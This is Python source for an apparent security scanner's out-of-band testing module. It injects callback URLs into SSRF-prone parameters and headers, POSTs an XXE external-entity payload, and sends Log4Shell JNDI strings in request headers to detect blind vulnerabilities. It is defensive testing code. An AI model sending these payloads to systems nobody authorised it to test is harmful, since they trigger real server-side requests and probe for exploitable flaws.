#!/usr/bin/env python3
"""
Wolf Hunter - OAST / Blind Vulnerability Tester

Uses the OAST callback server to catch out-of-band interactions that prove blind /
second-order vulnerabilities the response body never reveals:
  * Blind SSRF (url/redirect/webhook-style params + common headers)
  * Blind OOB injection / RCE canaries
  * XXE (external entity fetch)
  * Log4Shell-style JNDI canary (HTTP callback)

Each probe embeds a UNIQUE token; if the server calls back with that token, the
vulnerability is confirmed with high confidence. Gated by config["allow_oast"];
requires a callback host the target can reach (config["oast_host"]).
"""

import time
from datetime import datetime
from urllib.parse import urljoin, urlparse, urlencode
from rich.console import Console
from rich.panel import Panel

console = Console()

_SSRF_PARAMS = ["url", "uri", "next", "dest", "destination", "redirect", "redirect_uri",
                "return", "returnUrl", "callback", "webhook", "target", "file", "path",
                "continue", "data", "reference", "site", "html", "feed", "host", "port",
                "to", "out", "image", "img", "load", "page"]

_OOB_HEADERS = ["X-Forwarded-For", "X-Forwarded-Host", "Referer", "X-Api-Version",
                "User-Agent", "X-Wap-Profile", "Forwarded", "True-Client-IP"]


class OASTTester:
    """Out-of-band blind vulnerability testing via a callback server."""

    def __init__(self, target, config, result_store, tool_executor):
        self.target = target
        self.config = config
        self.results = result_store
        self.executor = tool_executor
        self.findings = []
        self.target_info = config.get("target_info", {})
        self.url = self.target_info.get("url", target)
        self.host = urlparse(self.url).netloc
        self.server = None
        self.session = self._pick_session()
        self.wait_seconds = 8

    # ──────────────────────────────────────────────────────────────
    def _pick_session(self):
        sessions = self.config.get("auth_sessions", {}) or {}
        for name in ("admin", "user"):
            if name in sessions:
                return sessions[name]
        if sessions:
            return next(iter(sessions.values()))
        import requests
        s = requests.Session()
        s.verify = False
        s.headers.update({"User-Agent": "WolfHunter/1.0"})
        return s

    # ──────────────────────────────────────────────────────────────
    def run(self):
        if self.config.get("allow_oast") is False:
            console.print("  [dim yellow]⚠ OAST testing disabled (allow_oast=False).[/]")
            return self.findings

        console.print(Panel("[bold cyan]📡 Running OAST / Blind Vulnerability Testing[/]",
                            border_style="cyan"))

        try:
            from core.oast.callback_server import OASTServer
            self.server = OASTServer(host=self.config.get("oast_host"),
                                     port=int(self.config.get("oast_port", 9999)))
            if not self.server.start():
                console.print("  [yellow]⚠ OAST server could not start; skipping OOB tests.[/]")
                return self.findings
        except Exception as e:
            console.print(f"  [yellow]⚠ Could not initialise OAST server: {e}[/]")
            return self.findings

        console.print(f"  [dim]Callbacks must be reachable at {self.server.host}:{self.server.port} "
                      f"(override with --oast-host for internet targets).[/]")

        try:
            probes = []
            probes += self._probe_ssrf_params()
            probes += self._probe_oob_headers()
            probes += self._probe_xxe()
            probes += self._probe_log4shell()

            console.print(f"  [cyan]Sent {len(probes)} OOB probe(s); waiting "
                          f"{self.wait_seconds}s for callbacks...[/]")
            time.sleep(self.wait_seconds)

            self._collect_results(probes)
        finally:
            self.server.stop()

        self.results.add_findings(self.findings)
        console.print(f"  [green]✓ OAST testing complete: {len(self.findings)} confirmed OOB finding(s)[/]")
        return self.findings

    # ──────────────────────────────────────────────────────────────
    def _candidate_urls(self):
        urls = []
        endpoints = self.results.get_data("endpoints", {}) or {}
        if isinstance(endpoints, dict):
            for e in (endpoints.get("all", []) or [])[:30]:
                full = e if str(e).startswith("http") else urljoin(self.url, str(e))
                urls.append(full)
        if not urls:
            urls = [self.url]
        # same host only
        return [u for u in urls if not urlparse(u).netloc or urlparse(u).netloc == self.host][:30]

    def _safe_get(self, url, headers=None):
        try:
            self.session.get(url, headers=headers or {}, timeout=10, allow_redirects=False)
        except Exception:
            pass

    # ──────────────────────────────────────────────────────────────
    def _probe_ssrf_params(self):
        """Inject a callback URL into common SSRF-prone query parameters."""
        probes = []
        for base in self._candidate_urls():
            for param in _SSRF_PARAMS:
                token = self.server.new_token()
                cb = self.server.payload_url(token)
                sep = "&" if "?" in base else "?"
                url = f"{base}{sep}{urlencode({param: cb})}"
                self._safe_get(url)
                probes.append({"token": token, "vector": f"SSRF param '{param}'",
                               "where": url, "vuln": "Blind SSRF",
                               "severity": "high", "owasp": "A10:2021 - Server-Side Request Forgery (SSRF)"})
        return probes

    def _probe_oob_headers(self):
        """Inject a callback URL/host into common OOB-reflected headers."""
        probes = []
        base = self.url
        for header in _OOB_HEADERS:
            token = self.server.new_token()
            cb = self.server.payload_url(token)
            # Host-style headers want a bare host; URL-style want the full URL.
            value = f"{self.server.host}:{self.server.port}/{token}" if "Host" in header or "For" in header or "IP" in header else cb
            self._safe_get(base, headers={header: value})
            probes.append({"token": token, "vector": f"OOB header '{header}'",
                           "where": f"{base} [{header}: {value}]", "vuln": "Blind SSRF / OOB header injection",
                           "severity": "high", "owasp": "A10:2021 - Server-Side Request Forgery (SSRF)"})
        return probes

    def _probe_xxe(self):
        """POST an XXE payload that fetches an external entity from the callback server."""
        probes = []
        token = self.server.new_token()
        cb = self.server.payload_url(token)
        xxe = (f'<?xml version="1.0"?>\n'
               f'<!DOCTYPE root [<!ENTITY xxe SYSTEM "{cb}">]>\n'
               f'<root>&xxe;</root>')
        try:
            self.session.post(self.url, data=xxe,
                              headers={"Content-Type": "application/xml"},
                              timeout=10, allow_redirects=False)
        except Exception:
            pass
        probes.append({"token": token, "vector": "XXE external entity",
                       "where": f"POST {self.url} (application/xml)", "vuln": "XML External Entity (XXE)",
                       "severity": "high", "owasp": "A05:2021 - Security Misconfiguration"})
        return probes

    def _probe_log4shell(self):
        """Send a JNDI canary in headers (log4shell-style); HTTP callback = likely vulnerable logging."""
        probes = []
        token = self.server.new_token()
        jndi = f"${{jndi:ldap://{self.server.host}:{self.server.port}/{token}}}"
        # Also an HTTP variant many canaries resolve
        headers = {"User-Agent": jndi, "X-Api-Version": jndi, "Referer": jndi}
        self._safe_get(self.url, headers=headers)
        probes.append({"token": token, "vector": "Log4Shell JNDI canary (headers)",
                       "where": f"{self.url} [JNDI in UA/Referer]", "vuln": "Log4Shell / JNDI injection",
                       "severity": "critical", "owasp": "A06:2021 - Vulnerable & Outdated Components"})
        return probes

    # ──────────────────────────────────────────────────────────────
    def _collect_results(self, probes):
        for p in probes:
            hits = self.server.get_interactions(p["token"])
            if hits:
                ev = "\n".join(f"- {h['method']} {h['path']} from {h['client']} @ {h['timestamp']}"
                               for h in hits[:5])
                self._add_finding(
                    f"Confirmed {p['vuln']} via {p['vector']}",
                    p["severity"],
                    f"An out-of-band callback was received after injecting a unique token, "
                    f"confirming {p['vuln']}. Injection point: {p['where']}.",
                    evidence=f"Callback token: {p['token']}\nInteractions:\n{ev}",
                    remediation="Validate/allow-list outbound destinations; disable external entity "
                                "resolution; patch vulnerable logging libraries; never fetch "
                                "user-supplied URLs server-side without strict controls.",
                    owasp=p["owasp"], cvss=8.6 if p["severity"] in ("high", "critical") else 5.0,
                )
                console.print(f"  [bold red]⚡ OOB HIT: {p['vuln']} via {p['vector']}[/]")

    # ──────────────────────────────────────────────────────────────
    def _add_finding(self, title, severity, description, evidence="", remediation="",
                     owasp="", tool="OAST Tester", endpoint="", cvss=0.0, cve=""):
        self.findings.append({
            "title": title, "severity": severity, "description": description,
            "evidence": evidence, "remediation": remediation, "owasp_category": owasp,
            "tool_used": tool, "module": "OASTTester", "cvss_score": cvss,
            "cve_id": cve, "endpoint": endpoint or self.url,
            "timestamp": datetime.now().isoformat(),
        })
